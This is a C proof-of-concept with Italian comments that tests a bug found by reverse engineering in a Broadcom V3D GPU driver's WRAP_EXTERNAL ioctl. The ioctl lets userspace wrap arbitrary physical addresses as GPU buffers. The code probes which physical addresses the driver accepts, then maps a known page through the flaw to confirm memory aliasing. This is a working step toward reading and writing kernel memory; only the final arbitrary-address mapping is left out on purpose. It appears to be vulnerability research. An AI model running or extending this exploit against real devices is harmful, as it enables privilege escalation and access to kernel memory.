// wrapmap.c - test STADIATO di v3d_gem_create_ext_ioctl (WRAP_EXTERNAL 0xC0286443)
// sul brcmv3d (/dev/dri/card0) del DTIW3930.
//
// Bug confermato da RE: create_ext valida il phys SOLO con
//   phys>0xFFF && size && (phys+size-1) <= *dev->dma_mask
// nessun controllo che il phys sia dentro il carveout GPU o fuori dalla RAM kernel.
// L'fd (+32) deve solo essere un fd aperto valido (fget), NON incrociato col phys.
//
// MODI:
//   (nessun arg)  -> SICURO: alloc nota + mappa il range accettato dall'ioctl per phys
//                    crescenti. SOLO creazione oggetti (nessun accesso a memoria) -> NO crash.
//   access        -> aggiunge il test di ALIASING su phys NOTO (il nostro BO): create_ext(phys_BO)
//                    + mmap + rilettura marker. Tocca solo RAM reale del nostro BO (rischio basso).
//   RISCHIOSO (NON incluso): mmap di un phys arbitrario kernel -> possibile OOPS -> reboot.
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <fcntl.h>
#include <unistd.h>
#include <errno.h>
#include <stdint.h>
#include <sys/ioctl.h>
#include <sys/mman.h>

#define GMEM_ALLOCATE 0xC0186441u   // 24B
#define GMEM_MAP      0xC0106442u   // 16B
#define WRAP_EXTERNAL 0xC0286443u   // 40B  (= v3d_gem_create_ext_ioctl)
#define GET_MEM_TOTAL 0x80086444u   // 8B
#define GEM_CLOSE     0x40086409u   // 8B

// create_ext struct (40B), indicizzata a u32:
//  [0]=phys_lo [1]=phys_hi [2]=size [3]=flags(0) [4]=handle_out [5]=hw_virt(0)
//  [6..7]=name_ptr(0,u64@+24) [8]=fd(+32) [9]=pad
static int create_ext(int fd, uint64_t phys, uint32_t size, int holdfd, uint32_t *handle_out, uint32_t *hw_out){
    uint32_t we[10]; memset(we,0,sizeof we);
    we[0]=(uint32_t)phys; we[1]=(uint32_t)(phys>>32); we[2]=size;
    we[3]=0; we[5]=0; we[8]=(uint32_t)holdfd;
    int r = ioctl(fd, WRAP_EXTERNAL, we);
    if(handle_out)*handle_out=we[4];
    if(hw_out)*hw_out=we[5];
    return r<0 ? -errno : 0;
}
static void gem_close(int fd, uint32_t h){ uint32_t c[2]={h,0}; ioctl(fd,GEM_CLOSE,c); }

int main(int argc, char**argv){
    int do_access = (argc>1 && !strcmp(argv[1],"access"));
    int do_mapoff = (argc>1 && !strcmp(argv[1],"mapoff"));
    int fd = open("/dev/dri/card0", O_RDWR);
    printf("open card0=%d\n", fd);
    if(fd<0){ perror("open"); return 1; }

    uint64_t total=0; ioctl(fd, GET_MEM_TOTAL, &total);
    printf("GET_MEM_TOTAL=0x%llx\n",(unsigned long long)total);

    // fd valido da passare a create_ext (fget deve avere successo). Usiamo un dup di card0.
    int holdfd = dup(fd);
    printf("holdfd(dup card0)=%d\n", holdfd);

    // --- alloc NOTA: un BO reale, per avere un phys legittimo e (in access) testare aliasing ---
    uint32_t al[6]; memset(al,0,sizeof al); al[0]=0x1000; al[1]=1;
    int r = ioctl(fd, GMEM_ALLOCATE, al);
    uint32_t bo_handle=al[2], bo_phys=al[3];
    printf("GMEM_ALLOCATE rc=%d handle=0x%x phys=0x%x\n", r, bo_handle, bo_phys);

    // --- STADIO SICURO: quali phys accetta create_ext? (solo creazione, nessun accesso) ---
    printf("\n== create_ext ACCEPT-MAP (solo creazione oggetti, nessun accesso memoria) ==\n");
    uint64_t probes[] = {
        0x1000ull, 0x100000ull, 0x1000000ull, 0x8000000ull,
        0x40000000ull, 0x80000000ull, 0x100000000ull, 0x200000000ull,
        (uint64_t)bo_phys
    };
    for(unsigned i=0;i<sizeof(probes)/sizeof(probes[0]);i++){
        uint32_t h=0,hw=0;
        int rc = create_ext(fd, probes[i], 0x1000, holdfd, &h, &hw);
        printf("  phys=0x%-12llx size=0x1000 -> rc=%d %s  handle=0x%x hw=0x%x\n",
               (unsigned long long)probes[i], rc,
               rc==0?"ACCETTATO":(rc==-22?"EINVAL(bound/flag)":rc==-14?"EFAULT":rc==-9?"EBADF(fd)":"err"),
               h, hw);
        if(rc==0) gem_close(fd, h);   // libera subito: nessun mmap, nessun accesso
    }

    if(do_mapoff){
        // SICURO: create_ext(phys_BO) + mmap_offset, SENZA mmap/accesso.
        // Dice se gli oggetti esterni sono CPU-mappabili (rc>=0) senza rischio crash.
        printf("\n== mapoff (SICURO: create_ext + mmap_offset, nessun accesso) ==\n");
        uint32_t h=0,hw=0;
        int rc=create_ext(fd,(uint64_t)bo_phys,0x1000,holdfd,&h,&hw);
        printf("  create_ext(phys_BO=0x%x) rc=%d handle=0x%x\n", bo_phys, rc, h);
        if(rc==0){
            uint32_t mp2[4]={h,0,0,0};
            int rm=ioctl(fd,GMEM_MAP,mp2);
            uint64_t off2=*(uint64_t*)&mp2[2];
            printf("  mmap_offset(ext) rc=%d errno=%d offset=0x%llx\n",
                   rm, rm<0?errno:0, (unsigned long long)off2);
            printf("  => ext CPU-mappabile: %s\n", rm==0?"SI (access ha senso)":"NO (serve path DMA-GPU)");
            gem_close(fd,h);
        }
    }
    if(do_access){
        // --- test ALIASING su phys NOTO (il nostro BO): rischio basso (RAM reale del BO) ---
        printf("\n== ALIASING test su phys NOTO 0x%x (rischio basso) ==\n", bo_phys);
        // 1) scrivi marker nel BO via il suo mapping normale
        uint32_t mp[4]={bo_handle,0,0,0};
        if(ioctl(fd,GMEM_MAP,mp)==0){
            uint64_t off=*(uint64_t*)&mp[2];
            void*m=mmap(0,0x1000,PROT_READ|PROT_WRITE,MAP_SHARED,fd,(off_t)off);
            if(m!=MAP_FAILED){ *(volatile uint32_t*)m=0xA5A5F00D;
                printf("  BO normale: scritto marker 0xA5A5F00D @phys 0x%x\n", bo_phys); }
            // 2) create_ext sullo STESSO phys, poi mmap_offset + mmap, rileggi
            uint32_t h=0,hw=0;
            int rc=create_ext(fd,(uint64_t)bo_phys,0x1000,holdfd,&h,&hw);
            printf("  create_ext(phys_BO) rc=%d handle=0x%x\n", rc, h);
            if(rc==0){
                uint32_t mp2[4]={h,0,0,0};
                int rm=ioctl(fd,GMEM_MAP,mp2);
                printf("  mmap_offset(ext) rc=%d errno=%d\n", rm, rm<0?errno:0);
                if(rm==0){
                    uint64_t off2=*(uint64_t*)&mp2[2];
                    printf("  ext map_offset=0x%llx -> mmap+accesso ORA (rischio)...\n",(unsigned long long)off2);
                    void*m2=mmap(0,0x1000,PROT_READ|PROT_WRITE,MAP_SHARED,fd,(off_t)off2);
                    printf("  mmap(ext)=%p errno=%d\n", m2, m2==MAP_FAILED?errno:0);
                    if(m2!=MAP_FAILED){
                        uint32_t v=*(volatile uint32_t*)m2;
                        printf("  readback via ext-mapping = 0x%x  (atteso 0xA5A5F00D => ALIASING OK=%d)\n",
                               v, v==0xA5A5F00D);
                        munmap(m2,0x1000);
                    }
                }
                gem_close(fd,h);
            }
            if(m!=MAP_FAILED) munmap(m,0x1000);
        }
    } else {
        printf("\n(per il test di aliasing con accesso: ./wrapmap access)\n");
    }

    if(bo_handle) gem_close(fd, bo_handle);
    if(holdfd>=0) close(holdfd);
    close(fd);
    return 0;
}
